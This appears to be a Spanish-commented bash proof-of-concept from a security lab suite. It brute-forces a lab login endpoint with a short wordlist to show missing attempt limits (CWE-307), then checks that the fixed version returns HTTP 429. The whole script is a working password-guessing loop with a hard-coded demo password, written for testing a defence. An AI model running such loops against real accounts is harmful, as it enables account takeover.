#!/usr/bin/env bash
# V07 - Sin control de intentos en login (CWE-307). Fuerza bruta con wordlist.
POC_ID=V07; source "$(dirname "$0")/lib.sh"
# Wordlist minima incorporada. La ultima es la contrasena real de dana (demo).
WORDS=(123456 password qwerty admin letmein dana-password-123)
# En vulnerable se adivina la de dana; en fixed se usa una cuenta aparte para
# no bloquear a dana (que otros PoC usan). En fixed solo buscamos el HTTP 429.
if [ "$TARGET" = vulnerable ]; then EMAIL="dana@lab.local"; else EMAIL="brute-victim@lab.local"; fi
FOUND=""; CODES=""
for w in "${WORDS[@]}"; do
  CODE="$(curl -s -o /dev/null -w '%{http_code}' -X POST "$BASE/api/auth/login" \
    -H 'Content-Type: application/json' --data-binary "{\"email\":\"$EMAIL\",\"password\":\"$w\"}")"
  CODES="$CODES $CODE"
  if [ "$CODE" = 200 ] || [ "$CODE" = 201 ]; then FOUND="$w"; break; fi
done
record "Codigos HTTP de los intentos ($EMAIL)" "$CODES"
record "Contrasena encontrada" "${FOUND:-ninguna (bloqueado)}"
if [ "$TARGET" = vulnerable ]; then
  [ "$FOUND" = "dana-password-123" ] && pass "contrasena adivinada por fuerza bruta sin bloqueo" || fail "no se completo la fuerza bruta"
else
  echo "$CODES" | grep -q 429 && pass "el servidor bloqueo (HTTP 429) tras varios intentos" || fail "no hubo rate limiting"
fi
